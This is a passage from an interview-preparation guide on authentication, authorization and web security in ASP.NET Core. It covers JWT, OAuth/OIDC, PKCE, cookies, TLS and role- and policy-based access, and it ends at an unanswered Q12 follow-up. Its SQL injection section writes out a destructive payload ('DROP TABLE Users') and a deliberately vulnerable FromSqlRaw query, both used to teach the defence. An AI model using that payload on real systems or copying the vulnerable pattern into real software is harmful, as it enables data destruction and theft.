# Category 14: Authentication, Authorization & Security

> **Target Role:** .NET Full-Stack Developer (2–3 Years Experience)  
> **Tech Baseline:** .NET 9 / .NET 10 (C# 13/14), ASP.NET Core Identity, EF Core 9/10, Angular (Standalone/Signals), React 18/19, MS SQL Server  
> **Relevance:** High-impact guide tailored for enterprise & public-sector portals (OIDC/PKCE SSO, JWT, RBAC, and VAPT/OWASP compliance).

---

## Table of Contents
- [Level 1 – Beginner (Q1–Q6)](#level-1--beginner)
- [Level 2 – Intermediate (Q7–Q14)](#level-2--intermediate)
- [Level 3 – Experienced (2–3 Years) (Q15–Q22)](#level-3--experienced-23-years)
- [Level 4 – Tricky & Follow-up Questions (Q23–Q27)](#level-4--tricky--follow-up-questions)
- [Quick Revision Cheat Sheet](#quick-revision-cheat-sheet)

---

## Level 1 – Beginner

**Q1. What is the difference between Authentication and Authorization? Which HTTP status codes represent each?**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
Authentication (**AuthN**) verifies *who* a user is (identity), while Authorization (**AuthZ**) determines *what* an authenticated user is allowed to do (permissions). In HTTP, a failed or missing authentication returns `401 Unauthorized`, whereas a failed authorization—where the user is known but lacks permission—returns `403 Forbidden`.

**Detailed Explanation:**  
- **Authentication (AuthN):** Happens first. The user proves their identity using credentials such as a username/password, an **OTP** (One-Time Password), a **JWT** (JSON Web Token), or a certificate. In ASP.NET Core, `app.UseAuthentication()` reads the incoming token or cookie and populates `HttpContext.User` (`ClaimsPrincipal`).
- **Authorization (AuthZ):** Happens second. Once `HttpContext.User` is populated, `app.UseAuthorization()` checks roles, claims, or policies (e.g., `[Authorize(Roles = "Admin")]`) to decide whether the request can proceed to the endpoint.
- **Legacy vs Modern:** In legacy .NET Framework (ASP.NET MVC 5 / Web Forms), authentication was configured in `web.config` (`<authentication mode="Forms">`) and authorization via `FormsAuthentication` / `RoleProvider`. In modern .NET 9/10, everything is configured via middleware and DI (Dependency Injection) in `Program.cs` using `AddAuthentication()` and `AddAuthorization()`.

| Aspect | Authentication (AuthN) | Authorization (AuthZ) |
| :--- | :--- | :--- |
| **Core Question** | "Who are you?" | "What are you allowed to do?" |
| **Execution Order** | Runs **first** | Runs **after** Authentication |
| **HTTP Failure Code** | `401 Unauthorized` (unauthenticated) | `403 Forbidden` (authenticated, no access) |
| **ASP.NET Core Middleware** | `app.UseAuthentication()` | `app.UseAuthorization()` |
| **Key Mechanisms** | Passwords, OIDC, JWT, Cookies, MFA | RBAC, Claims, Policies, Resource checks |
| **Result Object** | `ClaimsPrincipal` (`HttpContext.User`) | Allow / Deny (`Challenge` vs `Forbid`) |

**Practical Example:**  
In a public-sector portal, when a citizen tries to view their application without logging in, the API returns `401 Unauthorized` and redirects them to the login page. If a logged-in citizen tries to hit `/api/admin/approve-application`, the API knows who they are, sees they lack the `Officer` role, and returns `403 Forbidden`.

**Code Example:**
```csharp
// Program.cs (.NET 9/10)
app.UseAuthentication(); // 1. Identify user -> populates HttpContext.User
app.UseAuthorization();  // 2. Check permissions -> 401 if not logged in, 403 if no role

// Controller
[Authorize(Roles = "Officer")]
[HttpPost("approve/{id}")]
public IActionResult Approve(int id) => Ok();
```

**Follow-up Questions:**
- *Q: Why is `401` named "Unauthorized" if it means "Unauthenticated"?*  
  **A:** Historical naming in the HTTP/1.1 RFC 7235 specification; semantically `401` means "unauthenticated" and `403` means "unauthorized/forbidden."
- *Q: What happens if you put `app.UseAuthorization()` before `app.UseAuthentication()`?*  
  **A:** Authorization will always fail with `401` because `HttpContext.User` has not been populated yet.

**Common Mistake:**  
Returning `401 Unauthorized` when a logged-in user lacks permission to access an admin endpoint. That should be `403 Forbidden`.

---

**Q2. Explain the difference between Hashing, Encryption, and Encoding with examples.**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
**Hashing** is a one-way mathematical transformation used for integrity and password storage (irreversible). **Encryption** is a two-way transformation using a secret key to protect confidentiality (reversible with the key). **Encoding** is a reversible format conversion for safe data transport—not security—and requires no key.

**Detailed Explanation:**  
- **Hashing:** Produces a fixed-length digest from variable-length input. You cannot reverse a hash to get the original text. For passwords, fast hashes like **SHA-256** (Secure Hash Algorithm) or **MD5** (Message Digest 5) are *insecure* because GPUs can brute-force billions of hashes per second. Instead, use slow, salted, memory-hard algorithms: **Argon2id**, **BCrypt**, or **PBKDF2** (Password-Based Key Derivation Function 2).
- **Encryption:** Protects data at rest or in transit.
  - **Symmetric Encryption** (e.g., **AES-256** — Advanced Encryption Standard): Same key encrypts and decrypts. Very fast; used for database columns, files, or session payloads.
  - **Asymmetric Encryption** (e.g., **RSA** — Rivest–Shamir–Adleman, **ECC** — Elliptic Curve Cryptography): Public key encrypts, private key decrypts. Used in **TLS** (Transport Layer Security) handshakes and key exchange.
- **Encoding:** Converts binary/text into a safe representation (e.g., **Base64**, **Base64Url**, **URL Encoding**). Anyone can decode Base64 without a key—it provides **zero** security.

| Feature | Hashing | Encryption | Encoding |
| :--- | :--- | :--- | :--- |
| **Reversible?** | **No** (One-way) | **Yes** (Two-way with key) | **Yes** (Two-way, no key) |
| **Key Used?** | No (uses random **Salt** for passwords) | Yes (Symmetric or Asymmetric) | No |
| **Purpose** | Password storage, data integrity | Data confidentiality | Safe data transport/formatting |
| **Examples** | Argon2id, BCrypt, PBKDF2, SHA-256 | AES-256-GCM, RSA, ChaCha20 | Base64, UTF-8, URL Encoding |
| **JWT Usage** | Signature (`HMAC-SHA256` / `RS256`) | JWE (if payload encrypted) | Header & Payload (`Base64Url`) |

**Practical Example:**  
When storing a user's Aadhaar/PAN or bank account number in SQL Server, you **encrypt** it (AES-256) so the app can decrypt and display the last 4 digits. When storing the user's password, you **hash** it (PBKDF2/Argon2id) because you never need to read the original password—only verify it on login. When sending an image or JWT header over JSON/HTTP, you **encode** it (Base64/Base64Url).

**Code Example:**
```csharp
// 1. Hashing password in ASP.NET Core (uses PBKDF2 with HMAC-SHA256/512 + random salt)
var hasher = new PasswordHasher<User>();
string passwordHash = hasher.HashPassword(user, "MyStr0ngP@ss!");
var result = hasher.VerifyHashedPassword(user, passwordHash, "MyStr0ngP@ss!");

// 2. Encoding (NOT security!)
string encoded = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("hello"));
```

**Follow-up Questions:**
- *Q: Why do we add a "salt" when hashing passwords?*  
  **A:** A unique random salt per user ensures identical passwords produce different hashes, defeating precomputed Rainbow Table attacks.
- *Q: Is Base64 encoding a JWT payload secure?*  
  **A:** No. Anyone can Base64-decode a JWT payload. Never store secrets or PII (Personally Identifiable Information) like passwords or raw Aadhaar numbers in a standard JWT.

**Common Mistake:**  
Using SHA-256 (or worse, MD5) without a salt/work-factor for password hashing, or confusing Base64 encoding with encryption.

---

**Q3. Compare Session-Based Authentication (Stateful) vs Token-Based Authentication (Stateless JWT).**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
In **Session-based authentication**, the server creates a session in memory or Redis and sends only a `SessionId` inside a cookie; the server holds the state. In **Token-based authentication (JWT)**, the server issues a cryptographically signed token containing user claims; the client sends it on every request, and the server validates the signature without a database lookup.

**Detailed Explanation:**  
- **Session-Based (Stateful):**
  1. User logs in with credentials.
  2. Server validates credentials, stores session data (`UserId`, `Roles`, `Expiry`) in server memory, SQL Server, or Redis, and returns `Set-Cookie: SessionId=xyz; HttpOnly; Secure`.
  3. Browser automatically sends the cookie on every request.
  4. Easy to revoke immediately (just delete the session from Redis/DB).
- **Token-Based / JWT (Stateless):**
  1. User logs in; server signs a JWT with a secret or private key and returns it.
  2. Client (Angular/React) attaches `Authorization: Bearer <token>` on API calls (or stores it in an `HttpOnly` cookie via a BFF).
  3. Any microservice can verify the token independently using the signing key—no shared session store needed.
  4. Harder to revoke before expiry without extra infrastructure (e.g., short expiry + refresh token revocation list).

| Feature | Session-Based (Stateful) | JWT Token-Based (Stateless) |
| :--- | :--- | :--- |
| **Where State Lives** | Server (Memory / Redis / DB) | Client (inside the signed token) |
| **Transport** | `HttpOnly` Cookie (automatic) | `Authorization: Bearer` header (or Cookie) |
| **Scalability** | Requires sticky sessions or distributed cache (Redis) | Scales horizontally easily across microservices |
| **Revocation / Logout** | **Instant** (delete session on server) | **Harder** (valid until expiry unless blocklisted) |
| **Payload Size** | Tiny (just a Session ID) | Larger (grows with claims) |
| **CSRF Risk** | Yes (if cookies used without `SameSite`/anti-forgery) | No (if sent via `Authorization` header) |
| **Best Suited For** | Traditional server-rendered apps, BFFs | SPAs + distributed APIs, mobile apps, SSO |

**Practical Example:**  
In a monolithic ASP.NET Core MVC portal, cookie-based session authentication is simple and gives instant logout. In a microservices-based portal with an Angular SPA and multiple .NET Web APIs (e.g., Payment Service, Document Service, Auth Service), JWTs allow every API to validate the user without hitting the Auth database on every request.

**Follow-up Questions:**
- *Q: Can you use cookies to store a JWT?*  
  **A:** Yes. Storing a JWT in an `HttpOnly; Secure; SameSite=Lax` cookie combines XSS protection of cookies with stateless validation, though you must handle CSRF.
- *Q: Why did legacy .NET Framework apps struggle with stateful sessions in load-balanced environments?*  
  **A:** Default `InProc` session state lived in IIS worker process memory, requiring sticky sessions or `StateServer`/SQL Server session mode. Modern .NET uses `IDistributedCache` with Redis.

**Common Mistake:**  
Saying "JWT is always better than sessions." For single-server or BFF-backed apps where instant revocation and small headers matter, server-side sessions (with Redis) are often simpler and more secure.

---

**Q4. What is HTTPS, how does the TLS handshake work at a high level, and what is HSTS?**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
**HTTPS** (Hypertext Transfer Protocol Secure) is HTTP encrypted over **TLS** (Transport Layer Security). During the TLS handshake, the server proves its identity using an X.509 digital certificate, and both client and server negotiate a shared symmetric session key using asymmetric cryptography. **HSTS** (HTTP Strict Transport Security) is a response header that forces browsers to only connect over HTTPS, preventing downgrade attacks.

**Detailed Explanation:**  
- **TLS Handshake (Simplified TLS 1.3):**
  1. **ClientHello:** Browser sends supported TLS versions, cipher suites, and a key share.
  2. **ServerHello + Certificate:** Server picks a cipher suite, sends its **SSL/TLS Certificate** (signed by a trusted **CA** — Certificate Authority), and its key share.
  3. **Verification & Key Exchange:** Browser verifies the certificate against its trusted CA store and checks the domain name. Using **ECDHE** (Elliptic Curve Diffie-Hellman Ephemeral), both sides derive the same symmetric session key without ever sending it over the network.
  4. **Encrypted Traffic:** All subsequent HTTP requests/responses (headers, cookies, JWTs, body) are encrypted with fast symmetric encryption (e.g., AES-GCM).
- **HSTS (`Strict-Transport-Security`):** Even if a user types `http://portal.gov.in`, HSTS tells the browser to internally upgrade to `https://` *before* sending any network request, blocking Man-in-the-Middle (MitM) SSL-stripping attacks.

**Practical Example:**  
During VAPT (Vulnerability Assessment and Penetration Testing) audits on public-sector portals, "Missing HSTS Header" and "Weak TLS 1.0/1.1 Enabled" are top findings. In ASP.NET Core, `app.UseHsts()` adds the `Strict-Transport-Security` header in production.

**Code Example:**
```csharp
// Program.cs (.NET 9/10)
if (!app.Environment.IsDevelopment())
{
    app.UseHsts(); // Adds Strict-Transport-Security: max-age=2592000 (default 30 days)
}
app.UseHttpsRedirection();
```

**Follow-up Questions:**
- *Q: Why doesn't HTTPS use asymmetric encryption (RSA) for the entire HTTP session?*  
  **A:** Asymmetric encryption is orders of magnitude slower than symmetric encryption (AES). TLS uses asymmetric crypto only during the handshake to securely agree on a symmetric key.
- *Q: Why is `app.UseHsts()` skipped in `Development`?*  
  **A:** Because browsers cache HSTS policies for months, which can break local `http://localhost` development.

**Common Mistake:**  
Relying only on `app.UseHttpsRedirection()` without HSTS—the very first unencrypted `http://` request before the redirect can still be intercepted by an attacker.

---

**Q5. Explain Cookie security attributes: `HttpOnly`, `Secure`, and `SameSite` (`Strict`, `Lax`, `None`).**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
- **`HttpOnly`** blocks client-side JavaScript (`document.cookie`) from reading the cookie, mitigating **XSS** (Cross-Site Scripting) token theft.
- **`Secure`** ensures the browser only sends the cookie over **HTTPS**, preventing interception over plain HTTP.
- **`SameSite`** controls whether cookies are sent on cross-site requests to defend against **CSRF** (Cross-Site Request Forgery): `Strict` never sends cross-site, `Lax` sends only on top-level safe navigations (GET), and `None` sends on all cross-site requests (requires `Secure`).

**Detailed Explanation:**  
- **`HttpOnly`:** Crucial for authentication/session cookies. Even if an attacker injects malicious JS into your Angular/React app, they cannot exfiltrate an `HttpOnly` cookie via `document.cookie`.
- **`Secure`:** Never transmit auth cookies over unencrypted HTTP. In modern browsers, `SameSite=None` is **rejected** unless `Secure` is also set.
- **`SameSite` Modes:**
  - **`Strict`:** Cookie is *only* sent for same-site requests. Even clicking a link from Google or an email to your portal won't send the cookie on the initial load (can hurt UX for SSO).
  - **`Lax` (Modern browser default):** Cookie is withheld on cross-site subrequests (e.g., `<img>`, `fetch`, `POST` forms from evil.com), **but** is sent when a user clicks a normal link (`<a href="...">`) to your site. Ideal balance for most apps.
  - **`None`:** Cookie is sent on all cross-site requests (e.g., embedded iframes, cross-domain SSO callbacks). Must be paired with `Secure` and explicit CSRF tokens.

**Code Example:**
```csharp
Response.Cookies.Append("RefreshToken", token, new CookieOptions
{
    HttpOnly = true,                 // JS cannot read it
    Secure = true,                   // HTTPS only
    SameSite = SameSiteMode.Strict,  // Blocks cross-site sending
    Expires = DateTimeOffset.UtcNow.AddDays(7)
});
```

**Follow-up Questions:**
- *Q: If an OIDC Identity Provider redirects back to your app via a cross-site `POST` (`form_post`), what happens if your correlation cookie is `SameSite=Strict`?*  
  **A:** The browser drops the cookie on that cross-site POST, causing correlation/state validation to fail. Use `SameSite=None; Secure` for `form_post` OIDC callbacks, or `SameSite=Lax` for standard `GET` query callbacks.

**Common Mistake:**  
Setting `SameSite=None` without `Secure=true`—Chrome, Edge, and Firefox will silently ignore/reject the cookie.

---

**Q6. What is SQL Injection (SQLi) and how do parameterized queries prevent it?**  
**Difficulty:** Beginner  
**Priority:** Must Know  

**Interview Answer:**  
**SQL Injection** occurs when untrusted user input is concatenated directly into a SQL query string, allowing an attacker to alter the query's structure and read, modify, or delete database data. **Parameterized queries** prevent SQLi by sending the SQL command and user parameters separately to the database engine, so input is always treated strictly as data—never as executable SQL code.

**Detailed Explanation:**  
- **How SQLi Happens:** Concatenating `"SELECT * FROM Users WHERE Email = '" + email + "'"` lets an attacker pass `' OR '1'='1'; DROP TABLE Users;--`, turning data into SQL syntax.
- **How Parameterization Works:** When using `SqlParameter` in ADO.NET, Dapper (`@Email`), or **EF Core** (Entity Framework Core) LINQ queries, SQL Server compiles the execution plan with placeholders (`@p0`) and binds the user value strictly as a typed literal.
- **EF Core Trap (`FromSqlRaw` vs `FromSql`):** In EF Core, `FromSqlInterpolated` / `FromSql($"SELECT ... {userInput}")` automatically converts interpolated variables into `DbParameter`s, whereas `FromSqlRaw($"SELECT ... {userInput}")` with C# string interpolation is **vulnerable** to SQLi!

**Practical Example:**  
In a search endpoint on a citizen portal, if you dynamically build an `ORDER BY` or `WHERE` clause using string concatenation in a Stored Procedure (`EXEC('SELECT ... ' + @Filter)`), it is vulnerable even inside a Stored Procedure. Use `sp_executesql` with parameters or safe whitelisting for column names.

**Code Example:**
```csharp
// VULNERABLE (Legacy ADO.NET or bad EF Core FromSqlRaw)
var bad = context.Users.FromSqlRaw($"SELECT * FROM Users WHERE Email = '{email}'").ToList();

// SAFE: EF Core LINQ (auto-parameterized)
var safeLinq = await context.Users.Where(u => u.Email == email).ToListAsync();

// SAFE: EF Core 9/10 FromSql with FormattableString (auto-parameterized as @p0)
var safeRaw = await context.Users
    .FromSql($"SELECT * FROM Users WHERE Email = {email}")
    .ToListAsync();
```

**Follow-up Questions:**
- *Q: Are Stored Procedures automatically immune to SQL Injection?*  
  **A:** No! If a Stored Procedure builds dynamic SQL using string concatenation (`EXEC(@sql)`) instead of `sp_executesql` with parameters, it is still vulnerable.
- *Q: How do you safely handle dynamic `ORDER BY` column names in SQL/LINQ?*  
  **A:** Parameters cannot represent column names. Use an allowlist (`switch` expression mapping `"name"` -> `u => u.Name`).

**Common Mistake:**  
Thinking `FromSqlRaw($"... {var}")` is safe because it uses `$""` interpolation. In EF Core, `FromSqlRaw` takes a plain `string`, so C# interpolates it *before* EF Core sees it—always use `FromSql($"...")` or `FromSqlInterpolated($"...")`.

---

## Level 2 – Intermediate

**Q7. Explain the structure of a JWT, Claims, and HS256 vs RS256 signing.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
A **JWT** (JSON Web Token) has three Base64Url-encoded parts separated by dots: **Header.Payload.Signature**. The Header specifies the algorithm (`alg`) and token type (`typ`); the Payload holds **claims** (user data and metadata like `sub`, `exp`, `iss`); and the Signature guarantees integrity. **HS256** uses a single shared symmetric secret, while **RS256** uses an asymmetric private key to sign and a public key to verify.

**Detailed Explanation:**  
1. **Header:** `{"alg": "RS256", "typ": "JWT", "kid": "key-1"}`
2. **Payload (Claims):**
   - **Registered Claims:** `iss` (Issuer), `sub` (Subject/User ID), `aud` (Audience), `exp` (Expiration), `iat` (Issued At), `jti` (Unique Token ID).
   - **Custom/Private Claims:** `role`, `department_id`, `permissions`.
3. **Signature:** `Sign(Base64Url(Header) + "." + Base64Url(Payload), key)`
4. **HS256 vs RS256:**
   - **HS256 (HMAC-SHA256):** Symmetric. Every service that validates the token must also possess the secret key—meaning any compromised service could *forge* tokens. Best for single-monolith apps.
   - **RS256 (RSA-SHA256):** Asymmetric. Only the Identity Provider (Auth Server) holds the **private key** to sign tokens. Resource APIs fetch the **public key** via the **JWKS** (JSON Web Key Set) endpoint (`/.well-known/jwks.json`) to verify signatures. Standard for OIDC and microservices.

**Code Example:**
```csharp
// ASP.NET Core JWT Bearer Validation (Program.cs)
builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(options =>
    {
        options.Authority = "https://auth.portal.gov.in"; // Fetches JWKS public keys automatically
        options.Audience = "pace-api";
        options.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidateAudience = true,
            ValidateLifetime = true,
            ValidateIssuerSigningKey = true,
            ClockSkew = TimeSpan.FromSeconds(30) // Default is 5 mins!
        };
    });
```

**Follow-up Questions:**
- *Q: What is `ClockSkew` in `TokenValidationParameters` and why should you lower it?*  
  **A:** ASP.NET Core defaults `ClockSkew` to 5 minutes, meaning an expired token stays valid for 5 extra minutes. Reducing it to 30 seconds (or `TimeSpan.Zero`) tightens security.
- *Q: What is `kid` in the JWT header?*  
  **A:** Key ID—it tells the verifying API which public key in the JWKS endpoint was used to sign the token, enabling seamless key rotation.

**Common Mistake:**  
Not validating `Audience` (`aud`) or `Issuer` (`iss`), which allows a valid JWT issued for *another* application on the same Identity Provider to be accepted by your API.

---

**Q8. Why do we use both Access Tokens and Refresh Tokens? Explain Refresh Token Rotation and Revocation.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**Access Tokens** are short-lived (e.g., 5–15 minutes) and sent on every API call; if stolen, the blast radius is limited. **Refresh Tokens** are long-lived (e.g., 7–30 days) and used *only* at the Auth Server to obtain new access tokens without forcing the user to log in again. **Refresh Token Rotation** issues a brand-new refresh token on every use and invalidates the old one, enabling **reuse detection** if a token is stolen.

**Detailed Explanation:**  
- **Why Both?** A 30-day Access Token is dangerous because stateless JWTs cannot be easily revoked. Keeping Access Tokens short (e.g., 10 mins) and storing a stateful Refresh Token in the Auth Server's database/Redis gives both stateless API performance and stateful revocation.
- **Refresh Token Rotation:**
  1. Client sends `RefreshToken_1` to `/connect/token`.
  2. Server validates `RefreshToken_1`, marks it as *used*, and returns `NewAccessToken` + `RefreshToken_2`.
  3. **Reuse Detection (Security Net):** If an attacker steals `RefreshToken_1` and tries to use it after the legitimate user already rotated to `RefreshToken_2`, the server detects reuse of a consumed token and **immediately revokes the entire token family**, forcing re-authentication.
- **Revocation:** On user logout, password change, or admin deactivation, delete/revoke the Refresh Token in the DB (or call the OIDC `/revocation` endpoint).

**Practical Example:**  
In an Angular SPA using an interceptor, when an API returns `401` due to an expired Access Token, the interceptor queues concurrent failed requests, calls `/auth/refresh` once, gets a new Access Token, and replays the queued requests seamlessly.

**Code Example:**
```csharp
// Simplified Refresh Token Rotation check
var storedToken = await _db.RefreshTokens.FirstOrDefaultAsync(t => t.TokenHash == hash);
if (storedToken == null || storedToken.ExpiresAt < DateTime.UtcNow)
    return Unauthorized();

if (storedToken.IsUsed || storedToken.IsRevoked)
{
    // Potential token theft! Revoke all active tokens for this user/family
    await RevokeTokenFamilyAsync(storedToken.FamilyId);
    return Unauthorized("Token reuse detected.");
}

storedToken.IsUsed = true;
var newRefreshToken = CreateNewRefreshToken(storedToken.UserId, storedToken.FamilyId);
await _db.SaveChangesAsync();
```

**Follow-up Questions:**
- *Q: Should Refresh Tokens be JWTs or opaque random strings?*  
  **A:** Opaque cryptographically random strings (stored hashed in the DB) are preferred because they carry no payload and must be validated against the server anyway.
- *Q: How do you handle concurrent API calls in Angular/React when the Access Token expires?*  
  **A:** Use a mutex/flag (`isRefreshing`) with a `BehaviorSubject` (RxJS) or Promise lock so only **one** refresh request fires while other `401` calls wait for the new token.

**Common Mistake:**  
Returning the *same* static refresh token over and over without rotation, or storing plain-text refresh tokens in the database instead of hashing them (SHA-256).

---

**Q9. Explain OAuth 2.0 flows: Authorization Code, Client Credentials, and why the Implicit Flow is deprecated.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**OAuth 2.0** is an authorization framework for delegated access. The **Authorization Code Flow** (with **PKCE**) is used when a user logs in via a browser/mobile app: the app gets a short-lived authorization `code` and exchanges it on a secure back-channel for tokens. The **Client Credentials Flow** is for machine-to-machine (M2M) communication with no user involved. The **Implicit Flow** is deprecated because it exposes access tokens directly in the browser URL fragment (`#access_token=...`).

**Detailed Explanation:**  
- **Authorization Code Flow (+ PKCE):**
  1. App redirects user to `/authorize` with `client_id`, `redirect_uri`, `scope`, `code_challenge`.
  2. User authenticates and consents.
  3. Auth Server redirects back with `?code=abc123&state=...`.
  4. App exchanges `code` + `code_verifier` (and `client_secret` if confidential backend) at `/token` via a direct HTTPS POST to get Access/ID/Refresh tokens.
- **Client Credentials Flow:**
  - Used by a background worker, Azure Function, or microservice calling another API using only `client_id` + `client_secret` (or client certificate). No user context exists.
- **Why Implicit Flow (`response_type=token`) is Deprecated (OAuth 2.1):**
  - Tokens were returned in the URL `#fragment`, exposing them to browser history, referrer headers, malicious browser extensions, and XSS, with no way to authenticate the client or safely issue refresh tokens.

**Practical Example:**  
In a public-sector ecosystem, a citizen portal (Angular SPA) uses **Authorization Code + PKCE** to log in citizens, while an overnight .NET Worker Service syncing payment reconciliation reports with a banking API uses **Client Credentials**.

**Code Example:**
```csharp
// Client Credentials Flow (Machine-to-Machine) in .NET
var response = await httpClient.PostAsync("https://auth.example.com/connect/token",
    new FormUrlEncodedContent(new Dictionary<string, string>
    {
        ["grant_type"] = "client_credentials",
        ["client_id"] = "reconciliation-worker",
        ["client_secret"] = config["Auth:ClientSecret"]!,
        ["scope"] = "payments.read"
    }));
```

**Follow-up Questions:**
- *Q: What is the Resource Owner Password Credentials (ROPC) flow, and why is it also deprecated?*  
  **A:** ROPC sends the user's raw username/password directly to the client app to exchange for a token. It's deprecated in OAuth 2.1 because it breaks SSO, doesn't support MFA well, and teaches users to enter passwords into third-party apps.

**Common Mistake:**  
Using Client Credentials when a user is actually logged in, or still configuring `response_type=id_token token` (Implicit Flow) in new Angular/React SPAs instead of Authorization Code + PKCE.

---

**Q10. What is OpenID Connect (OIDC)? Compare OAuth 2.0 vs OIDC, and ID Token vs Access Token.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**OAuth 2.0** is an *authorization* protocol ("what can this app access?"), whereas **OpenID Connect (OIDC)** is an *authentication* identity layer built on top of OAuth 2.0 ("who is this user?"). OIDC introduces the **`openid` scope**, a standardized **ID Token** (always a JWT representing the user's identity), a Discovery document (`/.well-known/openid-configuration`), and the **UserInfo endpoint**.

**Detailed Explanation:**  
- **ID Token vs Access Token:**
  - **ID Token:** Intended **for the client app** (Angular/React/MVC) to know who logged in (`sub`, `name`, `email`, `auth_time`). Never send an ID Token as a Bearer token to call backend APIs!
  - **Access Token:** Intended **for the Resource Server (Web API)** to authorize API calls (`aud`, `scope`, `roles`). Clients should treat Access Tokens as opaque (even if they are JWTs).
- **UserInfo Endpoint (`/connect/userinfo`):** An OIDC-protected endpoint where the client sends the Access Token to retrieve additional profile claims (e.g., `address`, `phone_number`) to keep the ID Token small.

| Feature | OAuth 2.0 | OpenID Connect (OIDC) |
| :--- | :--- | :--- |
| **Primary Purpose** | **Authorization** (delegated API access) | **Authentication** (verifying user identity / SSO) |
| **Built On** | Standalone framework (RFC 6749) | Identity layer **on top of OAuth 2.0** |
| **Tokens Issued** | Access Token, Refresh Token | **ID Token** + Access Token + Refresh Token |
| **Access Token Format** | Not mandated (Opaque or JWT) | Same, but **ID Token is strictly a JWT** |
| **Standard Endpoints** | `/authorize`, `/token` | Adds `/userinfo`, `/.well-known/openid-configuration` |
| **Required Scope** | Custom (e.g., `api.read`) | Must include `openid` (plus `profile`, `email`) |

**Practical Example:**  
When integrating SSO in a government portal using an OIDC provider (Keycloak, Entra ID, or Duende IdentityServer), the Angular app requests `scope: "openid profile email pace-api"`. It reads the user's name from the **ID Token** to display "Welcome, Shivansh" in the navbar, and attaches the **Access Token** to `Authorization: Bearer` headers when calling the .NET Web API.

**Follow-up Questions:**
- *Q: Why shouldn't a backend API accept an ID Token for authorization?*  
  **A:** The ID Token's `aud` (Audience) is the *client app*, not the API, and it lacks API-specific `scope` claims. Accepting it violates OIDC security boundaries.

**Common Mistake:**  
Calling OAuth 2.0 an authentication protocol, or passing the ID Token to backend APIs instead of the Access Token.

---

**Q11. What is PKCE (Proof Key for Code Exchange), how do `code_verifier` and `code_challenge` work, and why do SPAs and mobile apps need it?**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**PKCE** (pronounced "pixy") is a security extension to the OAuth 2.0 Authorization Code flow that prevents **authorization code interception attacks**. Before redirecting to the login page, the client generates a random `code_verifier` and sends its SHA-256 hash (`code_challenge`). When exchanging the authorization `code` for tokens, the client must prove it owns the original `code_verifier`. SPAs and mobile apps need PKCE because they are **public clients** that cannot safely store a `client_secret`.

**Detailed Explanation:**  
- **The Problem Without PKCE:** In a mobile app (custom URI scheme) or SPA, a malicious app or browser extension could intercept the `?code=xyz` redirect. Since public clients don't have a `client_secret`, the attacker could exchange that `code` for tokens.
- **Step-by-Step PKCE Flow:**
  1. Client generates a high-entropy random string: `code_verifier`.
  2. Client computes: `code_challenge = Base64Url(SHA256(code_verifier))`.
  3. Client redirects user to `/authorize` with `code_challenge` and `code_challenge_method=S256`.
  4. Auth Server stores the `code_challenge` alongside the issued `code`.
  5. Client posts `code` + `code_verifier` to `/token`.
  6. Auth Server hashes the received `code_verifier` and checks if it matches the stored `code_challenge`. If not, the request is rejected.
- **OAuth 2.1 Mandate:** PKCE is now recommended for *all* clients, including confidential server-side apps.

**Code Example:**
```csharp
// Generating PKCE values in .NET (e.g., for BFF or Desktop/MAUI client)
using System.Security.Cryptography;
using System.Text;

byte[] bytes = RandomNumberGenerator.GetBytes(32);
string codeVerifier = Microsoft.AspNetCore.WebUtilities.Base64UrlTextEncoder.Encode(bytes);

byte[] challengeBytes = SHA256.HashData(Encoding.ASCII.GetBytes(codeVerifier));
string codeChallenge = Microsoft.AspNetCore.WebUtilities.Base64UrlTextEncoder.Encode(challengeBytes);
```

**Follow-up Questions:**
- *Q: Should you ever use `code_challenge_method=plain`?*  
  **A:** No. `plain` sends the `code_verifier` unhashed in the browser URL, defeating the purpose. Always use `S256`.

**Common Mistake:**  
Thinking PKCE replaces HTTPS or `state` parameter. PKCE protects the authorization code exchange; `state` protects against login CSRF; HTTPS protects the transport.

---

**Q12. Compare RBAC, Claims-Based Authorization, and Policy-Based Authorization in ASP.NET Core.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**RBAC** (Role-Based Access Control) grants access based on coarse-grained roles (e.g., `[Authorize(Roles = "Admin")]`). **Claims-Based Authorization** checks specific key-value attributes about the user (e.g., `Department = Finance`). **Policy-Based Authorization** (`[Authorize(Policy = "...")]`) is the modern, extensible ASP.NET Core model that combines roles, claims, and custom business rules into named, reusable policies.

**Detailed Explanation:**  
- **RBAC:** Simple, but leads to "role explosion" in complex apps (e.g., `DistrictOfficer_Bhopal_ReadOnly`, `DistrictOfficer_Indore_Approver`).
- **Claims-Based:** A claim is a statement about the user (`emp_id`, `district_code`, `clearance_level`). More granular than roles.
- **Policy-Based (Recommended in .NET 9/10):** Decouples authorization rules from controllers. You define a policy once in `Program.cs` and reference it by name on controllers or Minimal APIs (`.RequireAuthorization("CanApprove")`). Under the hood, even `[Authorize(Roles = "Admin")]` is converted into a policy by ASP.NET Core.

**Practical Example:**  
In a public-sector portal, instead of creating 50 roles, you define a `"SeniorOfficer"` policy requiring `Role == "Officer"` AND `ExperienceYears >= 5` AND `DistrictCode` claim present.

**Code Example:**
```csharp
// Program.cs
builder.Services.AddAuthorization(options =>
{
    options.AddPolicy("CanApproveApplication", policy =>
        policy.RequireRole("Officer", "Admin")
              .RequireClaim("DistrictCode")
              .RequireAssertion(ctx =>
                  ctx.User.HasClaim(c => c.Type == "Clearance" && int.Parse(c.Value) >= 2)));
});

// Controller or Minimal API
[Authorize(Policy = "CanApproveApplication")]
[HttpPost("approve")]
public IActionResult Approve() => Ok();
```

**Follow-up Questions:**
- *Q: How do you apply an authorization policy globally to all endpoints by default?*  
